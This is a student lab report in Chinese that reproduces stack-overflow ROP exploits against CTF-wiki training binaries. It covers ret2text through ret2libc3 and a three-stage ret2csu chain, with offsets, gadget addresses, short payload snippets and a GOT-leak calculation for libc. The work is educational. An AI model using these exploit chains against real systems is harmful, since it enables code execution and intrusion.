# 实验 2A：基于栈溢出的 ROP 利用

**姓名：**张之恒  
**学号：**202628015059034  
**课程：**《软件与系统安全》  
**实验题目：**课堂 ROP 案例复现与中级 ret2csu 拓展  
**Git 仓库：**https://github.com/zhiheng604-droid/software-security-exp2  
**完成日期：**2026 年 12 月 10 日

## 摘要

本实验围绕 Linux x86／x86-64 平台上的栈溢出与返回导向编程（Return-Oriented Programming，ROP）展开。实验首先复现 ret2text、ret2shellcode、ret2syscall、ret2libc1、ret2libc2、ret2libc3 六个课堂案例，再完成 CTF-wiki 中级 ROP 中 HITCON level5 的 ret2csu 利用。六个课堂案例覆盖了返回到程序已有代码、返回到注入 shellcode、通过 gadget 构造系统调用、调用程序 PLT 中的 libc 函数、利用多次返回写入字符串，以及泄漏 GOT 以定位 libc 等关键技术。拓展题进一步展示在 64 位环境下如何借助 __libc_csu_init 中的通用指令片段控制 rdi、rsi、rdx，并以三个阶段依次完成 libc 地址泄漏、数据写入和 execve 调用。

实验脚本统一使用 Python 3 与 pwntools。相较于直接照抄地址，本实验优先从 ELF 符号表、PLT／GOT 和 gadget 搜索结果推导利用所需信息，并加入 libc 基址页对齐检查、输入长度检查以及自动化测试标记。报告重点说明每条 ROP 链为何这样构造、不同方法的前提与限制，以及复现过程中容易出现的版本和同步问题。

**关键词：**栈溢出；ROP；ret2libc；ret2csu；GOT／PLT；ASLR；NX

# 1 实验任务与环境

## 1.1 实验任务

根据课程实验说明，A 作业要求复现课堂讲授的 4～5 种 ROP 利用，并从 CTF-wiki 中级或高级 ROP 中任选一题完成实验过程和 Writeup，正文不少于 4 页。本实验为减少“只完成部分课堂类型”的歧义，复现全部 6 个课堂案例，并额外选择中级 ret2csu 作为拓展题。

实验需要形成以下成果：

1. 六个课堂案例与一个拓展案例的可执行 EXP、原始源码和必要二进制材料；
2. 各题保护机制、漏洞原因、偏移计算、gadget 与地址来源、ROP 链布局及结果的分析；
3. 不同利用方法之间的比较、常见故障处理和可复用方法论；
4. 可复现的静态证据文件、CPU 级动态模拟日志与演示视频（真实内核复跑为可选项）；
5. 完整 Git 提交记录及课程规定格式的 ZIP 提交包。

## 1.2 实验环境

实验主机为 Apple Silicon macOS。该平台无法直接加载 i386／x86-64 的 Linux ELF，所以本实验把验证拆成静态与动态两层，并在同一条工具链上完成：

| 层次 | 工具 | 作用 |
|---|---|---|
| 静态层 | pwntools ELF／ROP、capstone、`gen_evidence.py` | 解析保护机制、PLT／GOT、符号、字符串与 gadget，输出到 `evidence/` |
| 动态层 | Unicorn + `emulate_all.py` | 映射 ELF 段并执行 ROP 链与 shellcode，用桩替代 libc 函数并检查寄存器与参数 |
| 可选复跑层 | x86_64 Linux + 32 位运行库 | 用 `run_all.sh` 在真实内核下做端到端验证 |

所有脚本使用 Python 3 与 pwntools，项目内 `.venv` 已安装 pwntools、Unicorn 与 capstone。macOS 不提供 i386 objdump，因此报告中的反汇编证据统一由 capstone 生成，避免依赖本机 binutils。

各题可进入对应目录后运行：

```bash
python3 exploit.py          # 交互式验证
python3 exploit.py TEST=1   # 自动发送 echo ROP_OK; exit 并检查输出
```

Mac 上执行 `bash run_emulation.sh` 可批量运行 7 题 CPU 模拟，日志写入 `results_mac/`，也可执行 `DRY_RUN=1 python3 ...` 校验全部 7 个脚本的 ELF 解析与载荷构造；`python3 gen_evidence.py` 用于重新生成全部静态证据。`setup_ubuntu.sh` 与 `run_all.sh` 供 Linux 实机复跑使用，依赖清单见 `requirements.txt`（包含 `pwntools`、`unicorn`、`capstone`）。

## 1.3 验证方法与边界

动态证据来自 CPU 级模拟，而非真实内核执行，原因有三点：实验主机是 arm64 macOS，无法加载 i386 ELF；Rosetta 仅覆盖 x86-64，且不提供 Linux 系统调用语义；ret2shellcode 还依赖 32 位内核的 `READ_IMPLIES_EXEC` 行为，只有在内核层才能精确复现。

模拟器的做法是按页映射 ELF 的 `PT_LOAD` 段，从 `main` 开始执行，并对依赖的 libc 函数打桩：`gets` 把 payload 写入目标地址，`system` 检查参数是否指向 `/bin/sh`，`write` 返回指定长度，`int 0x80` 检查 eax／ebx／ecx／edx。校验的是控制流、栈布局与参数，而不是“弹出了一个 shell”。

7 题均通过动态控制流验证：ret2text 与 ret2libc 系列到达参数正确的 `system` 调用，ret2shellcode 与 ret2syscall 到达寄存器正确的 `int 0x80`，ret2csu 完成 write 泄漏、16 字节 bss 写入与 execve 三阶段调用。模拟过程还揭示并修正了 ret2libc3 直接返回 `main` 导致的二次栈对齐问题，最终按课件返回 `_start`，两阶段均使用 112 字节偏移。

## 1.4 二进制保护概览

静态检查结果如下。除 ret2shellcode 外，课堂例题均为 32 位、无 Canary、无 PIE；ret2csu 为 64 位、无 Canary、无 PIE。

| 题目 | 架构 | NX／可执行区域 | PIE | Canary | 利用突破口 |
|---|---|---|---|---|---|
| ret2text | i386 | NX 开启 | 关闭 | 无 | gets 栈溢出，已有 system("/bin/sh") 代码 |
| ret2shellcode | i386 | 数据段仅 R/W，但 `PT_GNU_STACK` 带 X | 关闭 | 无 | gets 栈溢出，buf2 可复制并执行 shellcode |
| ret2syscall | i386 | NX 开启 | 关闭 | 无 | 静态二进制中存在充足 gadget 和 int 0x80 |
| ret2libc1 | i386 | NX 开启 | 关闭 | 无 | system@plt 与 /bin/sh 均已存在 |
| ret2libc2 | i386 | NX 开启 | 关闭 | 无 | 先用 gets 写入 /bin/sh，再调用 system |
| ret2libc3 | i386 | NX 开启 | 关闭 | 无 | 泄漏 GOT、计算 libc 基址、二次溢出 |
| ret2csu | amd64 | NX 开启 | 关闭 | 无 | CSU 通用 gadget 控制三个参数寄存器 |

# 2 ROP 原理与通用分析方法

## 2.1 ELF 双视图结构、动态装入与虚拟地址空间

在深入栈溢出与 ROP 构造之前，必须明确 ELF 二进制如何从磁盘格式映射为运行态进程虚拟内存（对应讲义第 4、6、7 页核心概念）：

1. **ELF 链接视图与执行视图**：ELF 文件同时携带面向编译链接的节表（Section Header：`.text` 代码节、`.rodata` 只读数据、`.data`/`.bss` 数据节、`.plt`/`.got.plt` 动态链接表）和面向操作系统装载器的段表（Program Header：`PT_LOAD` 定义以页对齐装入内核的 `RX`/`RW` 内存段；`PT_INTERP` 指明动态链接器如 `/lib64/ld-linux-x86-64.so.2`；`PT_GNU_STACK` 声明栈段是否带 `X` 可执行位；`PT_DYNAMIC` 与 `PT_GNU_RELRO` 指导符号解析和只读重定位）。
2. **动态装入与延迟绑定（Lazy Binding）**：当内核执行 `execve` 建立内存映射后，控制流先交由动态链接器初始化共享库映射；首次调用外部 `libc` 函数时，PLT 跳板引导 `_dl_runtime_resolve` 解析真实函数地址并回写至 GOT 表（`Partial RELRO` 下 `.got.plt` 保持可写），这正是 `ret2libc3` 泄漏已解析 GOT 条目、`ret2csu` 通过 `call qword ptr [r12 + rbx*8]` 间接解引用 GOT 指针的底层基础。
3. **进程虚拟地址空间与体系先天弱点**：Linux 进程从低地址到高地址依次排布 `.text/.rodata`、`.data/.bss`、向高地址扩展的 `Heap (brk)`、共享库与匿名页所在的 `mmap` 随机区（受 ASLR 控制），以及向低地址生长的 `Stack` 和高地址内核空间。由于冯·诺伊曼体系结构将指令与数据统一保存在同一虚拟地址空间且按字节编址，一旦栈缓冲区越界覆写返回地址或函数指针，硬件处理器无法仅凭内存字节自身区分“正常返回地址”与“攻击者伪造的地址”，从而催生了围绕 NX、Canary、PIE、ASLR 与 RELRO 的多层次攻防博弈。

## 2.2 从栈溢出到控制流劫持

32 位课堂例题中的 `main` 均包含 100 字节栈缓冲区，并无长度限制地调用 `gets`。编译后的栈帧除缓冲区外还包含对齐空间与保存的 `ebp`。调试可确认缓冲区首地址到保存的 `ebp` 相距 `0x6c` 字节，因此到函数返回地址的总偏移为：

```text
offset = 0x6c + 4 = 112 字节
```

其中额外的 4 字节对应 i386 下保存的 `ebp`。输入前 112 字节用于覆盖局部变量、对齐空间和保存的 `ebp`，随后的 4 字节覆盖原返回地址。函数尾声执行 `ret` 时，该值被弹入 `eip`，程序由此进入攻击者指定的代码位置。

ret2csu 使用 64 位栈帧，漏洞函数的缓冲区为 128 字节，保存的 `rbp` 为 8 字节，因此返回地址偏移为 `0x80 + 8 = 136` 字节。偏移必须与具体二进制调试结果一致，不能仅由 C 语言数组大小推断。

## 2.3 ROP 的本质

NX 使栈等数据区域不可执行，但并不阻止程序返回至已有代码。ROP 将程序或共享库中以 `ret` 结尾的短指令序列称为 gadget，通过栈上连续布置“gadget 地址—参数—gadget 地址”的形式，使每次 `ret` 都进入下一片段。攻击者由此复用已有指令完成寄存器赋值、内存读写、函数调用或系统调用。

ROP 成立至少需要两个条件：一是漏洞能够控制返回地址和后续栈内容；二是能够确定所需 gadget 或代码在运行时的地址。无 PIE 时主程序地址固定；ASLR 使 libc 等共享库基址随机化，但库内相对偏移不变，因此可以先泄漏一个已解析函数地址，再减去其在对应 libc 中的符号偏移得到基址。

## 2.4 i386 与 amd64 调用约定

i386 cdecl 主要通过栈传参。通过 `ret` 进入函数时，栈顶应依次布置函数返回地址和第一个参数。例如 `system("/bin/sh")` 的布局为：

```text
system 地址 | system 返回后的地址 | /bin/sh 地址
```

amd64 System V ABI 的前三个整数或指针参数分别通过 `rdi`、`rsi`、`rdx` 传递。ret2csu 的难点在于必须同时控制 `rdi`、`rsi`、`rdx` 三个参数寄存器，而紧凑型二进制本身往往缺少直接控制 `rdx` 的独立 gadget，因此需要借助 `__libc_csu_init` 中的通用初始化片段完成联动赋值。

## 2.5 通用分析流程

本实验采用以下流程：

1. 用 `file` 与 `checksec` 确定架构、链接方式和保护；
2. 结合源码与反汇编定位漏洞，确认可控输入长度；
3. 通过栈帧分析或调试计算返回地址偏移；
4. 盘点已有代码、字符串、PLT／GOT、可写段和 gadget；
5. 依据调用约定绘制栈布局，再编写 payload；
6. 处理多阶段输入输出同步，并检查 libc 版本是否匹配；
7. 用 `echo ROP_OK` 等明确标记验证是否真正获得命令执行能力；
8. 保存日志、证据文件、版本信息和 Git 记录，使结果可重复。

# 3 课堂案例复现

## 3.1 ret2text：返回到程序已有代码

程序 `secure()` 在随机数判断成立后调用 `system("/bin/sh")`，而 `main()` 中的 `gets(buf)` 允许覆盖返回地址。若直接返回 `secure()` 入口，仍会执行 `scanf` 和随机数比较，因此应返回至已经绕过判断、开始准备 `"/bin/sh"` 参数的位置。

静态核验得到：

```text
secure 入口：0x080485fd
目标位置：  0x0804863a = secure + 0x3d
溢出偏移：  112
```

核心 payload 为：

```python
payload = flat(b"A" * 112, 0x0804863a)
```

该例说明 ret2text 的关键不是机械地返回某个函数入口，而是选择能够满足寄存器、栈和前置条件的基本块入口。

`secure()` 的 checksec 与反汇编记录在 `ex2A_src/evidence/ret2text.txt`。`0x0804863a` 之后的第一条指令是 `mov dword ptr [esp], 0x8048763`，把 `/bin/sh` 的地址放进 cdecl 的第一个参数位置，紧接着便是 `call system@plt`；从这里进入正好跳过 `scanf` 和随机数比较。

## 3.2 ret2shellcode：复制并执行注入代码

程序没有可直接利用的 `system("/bin/sh")`，但 `strncpy(buf2, buf, 100)` 会把输入前 100 字节复制到全局 `buf2`（`0x0804a080`）。把 shellcode 放在输入开头、填充到 112 字节、再把返回地址覆盖为 `buf2`，即可在 `main` 返回后直接执行注入代码。

需要澄清一个常见误解：`buf2` 所在的 `PT_LOAD` 段在文件中只有 R/W 权限，并不含 X。它之所以能被当作代码执行，是因为该二进制声明了可执行栈——`PT_GNU_STACK` 的 flags 为 R/W/X。老版本的 32 位 Linux 内核据此为进程设置 `READ_IMPLIES_EXEC`，使所有可读页同时可执行，`buf2` 才获得了执行权。这一点可以用 `evidence/ret2shellcode.txt` 中 `PT_GNU_STACK flags=RWX` 与 `PT_LOAD flags=RW` 的对照直接确认。`exploit.py` 也相应地把断言从“buf2 在可执行段内”改为“PT_GNU_STACK 带 X 位”，这样地址或链接选项一旦变化就会立即报错。

```python
shellcode = asm(shellcraft.sh())
payload = shellcode.ljust(112, b"A") + p32(0x0804a080)
```

脚本还检查 `len(shellcode) <= 100`，避免 shellcode 超出 `strncpy` 的复制范围。严格来说，该例的核心是代码注入与返回跳转，不是依靠大量 gadget 完成计算的典型 ROP；将它与后续案例比较，可以清楚看到 NX 防护为何促使攻击者从“注入新代码”转向“复用已有代码”。

该例依赖 32 位内核的历史行为，不应把旧环境中的成功直接推论到现代系统。现代内核已经收紧了 `READ_IMPLIES_EXEC` 的适用范围，并且通常遵循 W^X：内存页不应同时可写和可执行。所以在较新发行版上，这道题即使拿到正确地址也可能在 `buf2` 处触发 SIGSEGV，这属于环境差异而不是 payload 错误。

`buf2` 地址、`PT_LOAD` 与 `PT_GNU_STACK` 的权限对照记录在 `ex2A_src/evidence/ret2shellcode.txt`；脚本里 `len(shellcode) <= 100` 的断言与 `strncpy` 的副本长度对应，超出会在发送前直接报错。

## 3.3 ret2syscall：用 gadget 构造 execve

ret2syscall 没有可直接调用的 `system`，但静态链接二进制包含 `/bin/sh`、寄存器控制 gadget 和 `int 0x80`。i386 Linux 中，`execve("/bin/sh", NULL, NULL)` 要求：

| 寄存器 | 目标值 | 含义 |
|---|---|---|
| eax | 11（0xb） | execve 系统调用号 |
| ebx | `/bin/sh` 地址 | 第一个参数 |
| ecx | 0 | argv 为 NULL |
| edx | 0 | envp 为 NULL |

静态核验得到以下地址：

```text
pop eax ; ret                         0x080bb196
pop edx ; pop ecx ; pop ebx ; ret     0x0806eb90
int 0x80                              0x08049421
/bin/sh                               0x080be408
```

ROP 链依次为：

```text
112 字节填充
pop eax ; ret
0xb
pop edx ; pop ecx ; pop ebx ; ret
0
0
binsh
int 0x80
```

三段 gadget 的 `ret` 将控制流依次交给下一段。这里栈既保存控制流，也保存 `pop` 指令所需数据，参数顺序必须与 gadget 中 `pop` 的顺序严格一致。

脚本用 `ROP(elf)` 和 `elf.search` 现场解析三段 gadget 与 `/bin/sh` 的地址，解析结果保存在 `evidence/ret2syscall.txt`。`emulate_ret2syscall.py` 在 `int 0x80` 处打印寄存器状态，日志 `results_mac/ret2syscall.log` 中记录为 eax=0xb、ebx=0x80be408、ecx=0、edx=0。

## 3.4 ret2libc1：直接构造 system 栈帧

程序虽然 `secure()` 中执行的是 `system("shell!?")`，但主程序仍导入 `system`，且 `.rodata` 中存在 `/bin/sh`。这样就不必计算 libc 基址，直接使用：

```text
system@plt = 0x08048460
/bin/sh    = 0x08048720
```

payload 为：

```python
payload = flat(b"A" * 112, system_plt, 0xdeadbeef, binsh)
```

`0xdeadbeef` 占据 `system` 返回地址的位置。`system` 并不知道自己由 `call` 还是 `ret` 进入，只按 cdecl 约定读取栈，因此伪造返回地址和参数即可完成调用。正式脚本也可以将该位置换成有效 `exit` 地址，使 shell 退出后程序干净结束。

两个地址记录在 `evidence/ret2libc1.txt`：`system@plt=0x08048460`，`/bin/sh=0x08048720`。模拟日志 `results_mac/ret2libc1.log` 中可以看到 `system@plt received /bin/sh at 0x8048720`。

## 3.5 ret2libc2：二次输入写入 /bin/sh

ret2libc2 保留 `system`，但删除了二进制中的 `/bin/sh`。可写全局数组 `buf2` 位于 `0x0804a080`，程序又导入 `gets`，于是可拆成两步：先 `gets(buf2)` 写入字符串，再 `system(buf2)`。

第一条链的关键布局为：

```text
gets@plt
pop ebx ; ret       # 作为 gets 的返回地址，并清理一个栈参数
buf2                # gets 参数，随后被 pop 到 ebx
system@plt
0xdeadbeef          # system 返回地址
buf2                # system 参数
```

静态核验地址为 `gets@plt = 0x08048460`、`system@plt = 0x08048490`、`pop ebx ; ret = 0x0804843d`。第一行 payload 发送后，脚本再发送 `/bin/sh\x00`，使第二次 `gets` 将其写入 `buf2`。

另一种更短的链可以把 `system` 直接作为 `gets` 的返回地址，并布置两个 `buf2` 参数。但使用 `pop ebx ; ret` 的版本更清楚地展示“函数返回后清理参数并继续 ROP”的通用思路，本实验也把它作为主方案。

`gets@plt`、`system@plt`、`pop ebx ; ret` 与 `buf2` 的地址记录在 `evidence/ret2libc2.txt`。模拟器按调用顺序记录两次 `gets` 的目标地址，并确认 `system` 收到的 `buf2` 内容为 `/bin/sh`，结果在 `results_mac/ret2libc2.log`。

## 3.6 ret2libc3：泄漏 GOT 并分两阶段利用

ret2libc3 同时缺少可用的 `system` 地址和 `/bin/sh` 字符串，但动态链接提供了 PLT／GOT。某个 libc 函数完成延迟绑定后，其 GOT 项保存运行时真实地址。第一阶段调用 `puts(__libc_start_main@got)` 输出该地址，然后按课件返回 `_start`，重新经过标准程序入口并再次触发溢出。

静态核验得到：

```text
puts@plt               = 0x08048460
__libc_start_main@got  = 0x0804a024
_start                 = 0x080484d0
```

第一阶段：

```text
112 字节填充 | puts@plt | _start | __libc_start_main@got
```

脚本精确读取 4 字节泄漏值，并按下式计算：

```text
libc_base = leaked___libc_start_main - libc.sym["__libc_start_main"]
system    = libc_base + libc.sym["system"]
binsh     = libc_base + offset_of("/bin/sh")
exit      = libc_base + libc.sym["exit"]
```

脚本要求 `libc_base` 按 `0x1000` 页对齐，以尽早发现 libc 文件不匹配或接收解析错误。第二阶段再次使用 **112 字节**填充：

```text
112 字节填充 | system | exit | binsh
```

动态模拟证明，若第一阶段直接返回 `main`，第二次进入时的栈对齐会改变，继续套用 112 字节将跳到 `0x41414141`。原仓库旧脚本采用 `main + 104` 的配套组合，本实验则按课件采用 `_start + 112`；两种写法的入口环境不同，不能混搭。旧脚本的 Python 2 字符串写法也已统一迁移至 Python 3。

本地复现通过 `lab_common.resolve_libc_path()` 优先读取 `LIBC_PATH` 环境变量，未指定时在 Linux 下调用 `ELF(...).libc` 自动匹配系统动态链接器实际装载的运行时 libc（如 `/lib/i386-linux-gnu/libc.so.6`，并兼容 `LD_PRELOAD`），避免误用随题附带的旧版 2.23 `libc.so` 导致基址偏移失配；若指定 `REMOTE=host:port` 远端靶机或处于 macOS 离线分析环境，则回退读取随题附带的 `libc.so`。脚本中的页对齐断言作为最终自检防线，一旦基址低 12 位不为零会立即中断。若攻击远程目标，仍必须确认目标真实 libc 版本或通过多组泄漏地址进行指纹识别，不能盲目套用本机偏移。

`puts@plt`、`__libc_start_main@got` 与 `_start` 的地址记录在 `evidence/ret2libc3.txt`。模拟器还原了经 `_start` 重启的两阶段过程，泄漏值 0xf7518540 减去 `__libc_start_main` 的符号偏移后得到基址 0xf7500000，通过页对齐断言，日志见 `results_mac/ret2libc3.log`。

# 4 中级拓展：ret2csu（HITCON level5）

## 4.1 题目条件、保护属性与关键地址核对

`level5` 为 64 位 x86-64 动态链接程序（编译开启 `NX`，未开启 `PIE` 与 `Stack Canary`，处于 `Partial RELRO`）。源码 `vulnerable_function()` 仅在栈上分配 `128` 字节局部缓冲区，却调用 `read(STDIN_FILENO, buf, 512)` 读入最多 `512` 字节，在保存 `rbp`（8 字节）之后直接越界覆写返回地址，总溢出偏移为 `0x80 + 8 = 136` 字节。

与基础课堂案例相比，本题的显式约束在于：主程序自身既不包含 `system@plt`，也不存在 `/bin/sh` 字符串；二进制导出的外部交互能力仅限于 `write@plt` 与 `read@plt`。同时在 64 位 System V AMD64 ABI 下，前三个参数分别依赖 `rdi`、`rsi`、`rdx` 传递，而紧凑型小体量可执行文件往往缺失独立修改 `rdx` 的简单 gadget（如 `pop rdx ; ret`）。因此，本题转向复用 GCC 默认链接进 CRT 启动代码的通用函数 `__libc_csu_init`。

基于 `gen_evidence.py` 与 `static_check.py` 对随题二进制 `ret2csu/level5` 的实测解析，锁定全部关键符号如下（注意：网上存在另一版同名 `level5` 二进制，其 `__libc_csu_init` 偏移完全不同，脚本已通过严格断言防止错配）：

| 符号 / 地址项 | 实测地址 | 所在段与作用说明 |
|---|---|---|
| `main` | `0x400564`（随 `level5` 符号解析） | 输出 `"Hello, World\n"` 并再次调用 `vulnerable_function()` |
| `__libc_csu_init` | `0x4005c0` | CRT 初始化通用函数，包含联动寄存器赋值与循环调用片段 |
| `csu_call`（`__libc_csu_init + 0x40`） | `0x400600` | 将 `r13/r14/r15d` 分别传入 `rdx/rsi/edi` 并执行 `call [r12 + rbx*8]` |
| `csu_pop`（`__libc_csu_init + 0x5a`） | `0x40061a` | 从栈依次弹出 `rbx`、`rbp`、`r12`、`r13`、`r14`、`r15` 后返回 |
| `write@got` / `read@got` | 动态由 `elf.got` 解析 | 供 `csu_call` 间接解引用调用并泄露运行态 `libc` 地址 |
| `.bss` 起始区 | 动态由 `elf.bss()` 解析（`< 4GB`） | 用于阶段二写入 `execve` 运行态指针（8 字节）与 `"/bin/sh\x00"`（8 字节） |

## 4.2 两段通用 gadget

弹栈段执行：

```asm
pop rbx
pop rbp
pop r12
pop r13
pop r14
pop r15
ret
```

调用段执行：

```asm
mov rdx, r13
mov rsi, r14
mov edi, r15d
call qword ptr [r12 + rbx*8]
add rbx, 1
cmp rbx, rbp
jnz 调用段
```

据此可以建立精确的寄存器传递映射：`r13 -> rdx`、`r14 -> rsi`、`r15d -> edi`。令 `rbx = 0`、`rbp = 1`，则首次执行 `call qword ptr [r12 + rbx*8]` 即等同于 `call qword ptr [r12]`，随后 `add rbx, 1` 使 `rbx == rbp`，`cmp/jne` 条件不再满足，从而顺序向下脱离循环。

值得特别留意两条硬件与 ABI 细节：
1. **间接寻址解引用约束**：`call qword ptr [r12]` 取的是 **`r12` 所指内存里保存的 8 字节函数地址**，而不是直接跳转 `r12` 自身。因此阶段一/二必须传入 `write@got`、`read@got`，阶段三必须先将 `execve` 真实地址写入 `.bss` 后再传入 `r12 = bss`。
2. **`r15d -> edi` 的 32 位零扩展特性**：指令 `mov edi, r15d` 只保留 `r15` 的低 32 位并将 `rdi` 高 32 位清零。该特性对文件描述符（`0`、`1`）以及非 PIE 主程序的低地址 `.bss` / `.got`（均小于 `0x100000000`）完全成立；但若开启 PIE 使得目标字符串处于 `0x5555...` 高地址空间，`edi` 截断将导致指针无效，必须改用 `pop rdi ; ret` 补全第一参数（实际开发中 Stage 3 也可配合 `pop rdi ; ret` 与 `ret` 保证严格 16 字节栈对齐）。

调用段退出循环后，指令流顺序经过 `add rsp, 8`（8 字节）与 6 次 `pop`（`6 × 8 = 48` 字节），总计消耗 **`0x38`（56）字节** 填充数据，最后由 `0x400624` 的 `ret` 拾取下一返回地址。通用 CSU 栈帧模板如下：

| 栈内容 | 作用 |
|---|---|
| 136 字节填充 | 覆盖缓冲区与保存的 rbp |
| csu_pop | 进入六寄存器弹栈段 |
| rbx=0、rbp=1 | 控制间接寻址和循环次数 |
| r12、r13、r14、r15 | 分别控制调用指针、rdx、rsi、edi |
| csu_call | 执行参数搬移和间接调用 |
| 0x38 字节填充 | 被吸收栈与六次弹栈消耗 |
| main | 返回主函数以便下一阶段 |

## 4.3 三阶段利用全过程与同步机制

本实验采用确定性的三阶段流水线依次完成信息泄露、载荷写入与系统命令执行，各阶段在栈布局、负载尺寸及输入输出同步上满足严格不变式：

| 阶段 | 目标调用与语义 | 关键寄存器参数（`r12`, `r13(rdx)`, `r14(rsi)`, `r15(edi)`） | 下一跳返回地址 | 关键工程约束 |
|---|---|---|---|---|
| 阶段一 | `write(1, write@got, 8)` | `r12=write@got`, `r13=8`, `r14=write@got`, `r15=1` | `main` | 精确读取 `recvn(8)` 并检验 `(write_addr - libc.sym['write']) & 0xfff == 0` |
| 阶段二 | `read(0, bss, 16)` | `r12=read@got`, `r13=16`, `r14=bss`, `r15=0` | `main` | CSU 链总长 `< 512B` 防吞包；返回 `main` 前向 `.bss` 写入 `execve_addr + "/bin/sh\x00"` |
| 阶段三 | `call [bss]` 即 `execve(bss+8, 0, 0)` | `r12=bss`, `r13=0`, `r14=0`, `r15=bss+8` | `main` | 复用 libc `execve` 而非 `system`，直接避免旧版本 `system` 内部的 `movaps` 栈对齐异常 |

**关键实现解析：**
1. **阶段一（泄露运行时 `write`）**：利用已经执行过 `puts("Hello, World")` 或完成绑定的 GOT 表项，通过 `write(1, write@got, 8)` 打印出 8 字节运行时地址，结合 `lab_common.resolve_libc_path()` 自动匹配的运行时 `libc` 算出 `libc_base` 与 `execve_addr`：

```text
libc_base   = write_addr - libc.sym["write"]
execve_addr = libc_base + libc.sym["execve"]
```

2. **阶段二（安全写入 `.bss` 与消除 `sleep` 竞态）**：调用 `read(0, bss, 16)` 随后发送 `p64(execve_addr) + b"/bin/sh\x00"`。关键难点在于漏洞函数本身是 `read(0, buf, 512)`：若阶段二第一条 CSU 链过短且紧接着连续发送 16 字节数据，内核可能把两者合并进同一次 512 字节 `read()` 而吞掉 `.bss` 数据。脚本一方面断言 `len(payload) < READ_SIZE (512)`，另一方面通过 `wait_banner()` 严格等待下一轮 `main` 输出 `"Hello, World\n"`——收到横幅即可证明上一轮 `read()` 已经返回并完成栈重建，用零延迟的状态机同步彻底取代脆弱的 `time.sleep()`。
3. **阶段三（执行 `execve`）**：此时 `.bss` 首 8 字节保存 `execve` 真实地址，`bss + 8` 保存 `"/bin/sh\x00"`。构造 `r12=bss`、`r15=bss+8`、`r14=0`、`r13=0` 进入 `csu_call`，执行 `call qword ptr [r12]` 即等价调用 `execve("/bin/sh", NULL, NULL)`。相比调用 `system()`，直接以三参数执行 `execve` 不仅能清晰展现 CSU 对 `rdx`/`rsi`/`rdi` 三参数的完整控制能力，也对栈 16 字节对齐更稳健。

## 4.4 CTF-wiki 中级 ROP 思路横向比较

在 CTF-wiki 中级 ROP 谱系中，除了以 `level5` 为代表的 `ret2csu` 外，常见的替代或同类技术还包括 `SROP (Sigreturn Oriented Programming)` 与 `BROP (Blind ROP)`，三者在利用前提上的取舍对照如下：

| 技术流派 | 核心原语来源 | 是否依赖源码/本地二进制 | 参数控制能力与主要代价 |
|---|---|---|---|
| `ret2csu`（本题采用） | `__libc_csu_init` 通用寄存器弹出与间接调用片段 | 需要（至少可静态检索 GOT 与 CSU） | 稳定同时控制 `rdi/rsi/rdx` 并支持多次跳转；单轮链较长（需约 256+ 字节溢出空间） |
| `SROP` | 伪造 `sigcontext` 信号帧并触发 `rt_sigreturn` 系统调用（`rax=15`） | 需要能控制 `rax=15` 与 `syscall` | 可一次性重置全部通用寄存器与栈指针；对现代带严格栈/信号校验环境更敏感，需要较大连续栈空间 |
| `BROP` | 无二进制条件下通过响应侧信道盲测栈偏移、`stop gadget` 与 `csu` | 无需提前下载 ELF（纯远程探测） | 工程试错轮次高，一旦拿到远端镜像通常仍收敛至 `ret2libc` 或 `ret2csu` 进行最终利用 |

`__libc_csu_init` 的完整反汇编记录在 `evidence/ret2csu.txt`，其中 `csu_call=0x400600`、`csu_pop=0x40061a`，与 `ret2csu/exploit.py` 及 `static_check.py` 断言完全一致；三阶段动态控制流与寄存器验证日志见 `results_mac/ret2csu.log`。

# 5 不同利用思路的比较

| 方法 | 所需条件 | 是否需 libc 泄漏 | 主要优点 | 主要限制 |
|---|---|---|---|---|
| ret2text | 程序已有合适代码块 | 否 | 链最短，便于理解控制流劫持 | 目标代码必须满足前置条件 |
| ret2shellcode | 内核把可读页映射为可执行（历史行为） | 否 | 可直接执行任意 shellcode | 依赖旧内核策略，与现代 W^X 不符 |
| ret2syscall | 足够 gadget、syscall 指令与字符串 | 否 | 不依赖动态 libc 版本 | 静态大 binary 更容易满足，普通程序未必有 gadget |
| ret2libc1 | system 与 /bin/sh 均可定位 | 否 | 能直接展示 libc 函数调用栈 | 条件过于理想 |
| ret2libc2 | 有输入函数、可写区和 system | 否 | 通过二次输入补齐缺失字符串 | 需要连续控制多个函数调用 |
| ret2libc3 | 可输出 GOT、可再次触发漏洞 | 是 | 能绕过 ASLR 并调用完整 libc | 强依赖 libc 匹配和接收解析 |
| ret2csu | 有兼容 CSU gadget、可多次触发漏洞 | 是 | 可控制 amd64 前三个参数 | 链较长，CSU 随编译器版本变化 |

从防御角度看，NX 只阻止直接执行注入数据，不能单独阻止代码复用；ASLR 增加地址预测难度，但信息泄漏可恢复基址；无 PIE 又使主程序 gadget、PLT／GOT 地址保持固定；无 Canary 则让连续栈覆盖更容易直达返回地址。这些机制需要组合部署，并配合安全输入函数、最小权限和编译器现代防护。

# 6 复现中的关键问题与处理

## 6.1 Python 2 与 Python 3 的差异

旧 EXP 中 `'A' * 112` 是文本字符串，而 Python 3 的 pwntools 需要 `bytes`。本实验统一改为 `b"A"`、`b"/bin/sh\x00"`，并用 `flat` 或 `p32／p64` 生成二进制地址。泄漏数据采用 `recvn(4)` 或 `recvn(8)` 精确读取，避免把后续提示文本混入地址。

## 6.2 libc 与动态加载器匹配

直接 `LD_PRELOAD` 一个不同版本的完整 libc 可能与系统 loader 冲突。本地实验采用“运行时使用哪个 libc，就分析哪个 libc”的方式。远程利用则必须取得目标 libc 或使用可靠的版本识别方法。`libc_base & 0xfff == 0` 只能作为合理性检查，不能替代版本匹配。

## 6.3 输入输出同步

`sendlineafter` 用于等待题目提示，避免在程序尚未进入读取函数时盲目发送。ret2libc3 第一阶段先读 4 字节地址，再等待第二次提示；ret2csu 用 `Hello, World` 区分三轮 `main`，并通过“payload 严格小于 512 字节 + 每轮等待 banner”保证两次输入不会被同一次 `read` 合并。

## 6.4 不盲抄同名题地址

静态核验曾发现另一个 level5 的 `__libc_csu_init` 与本题不同。最终脚本通过断言检查 `csu_call=0x400600`、`csu_pop=0x40061a`。这一事实说明 Writeup 应记录 binary 来源、Build ID 或 SHA-256，而不能只写题目名称。

## 6.5 自动验证而非“看似弹 shell”

每题支持 `TEST=1`：获得 shell 后自动发送 `echo ROP_OK; exit`，只有输出中出现明确标记才判定通过。这种方式比仅凭进程没有退出或出现交互提示更可靠，也便于批量复测和保存日志。

# 7 利用方法总结

